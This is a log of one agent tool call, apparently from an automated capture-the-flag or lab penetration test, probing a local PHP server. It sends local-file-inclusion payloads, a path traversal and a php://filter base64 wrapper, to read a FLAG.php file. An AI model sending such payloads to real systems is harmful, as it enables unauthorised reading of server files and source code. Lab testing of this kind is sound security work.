# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s，返回2个LFI响应；若仍Post not found则记录否定结论","directly_call_identifier":"probe_flag_in_post","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32868/post.php","concurrent":1,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","paths":"/?id=ScriptKiddie.php/../FLAG.php\n/?id=php://filter/read=convert.base64-encode/resource=ScriptKiddie.php/../FLAG.php","redirect-times":3,"timeout":10},"next_movements":[{"id":"path_bypass_5variants","op":"doing"}]}
```

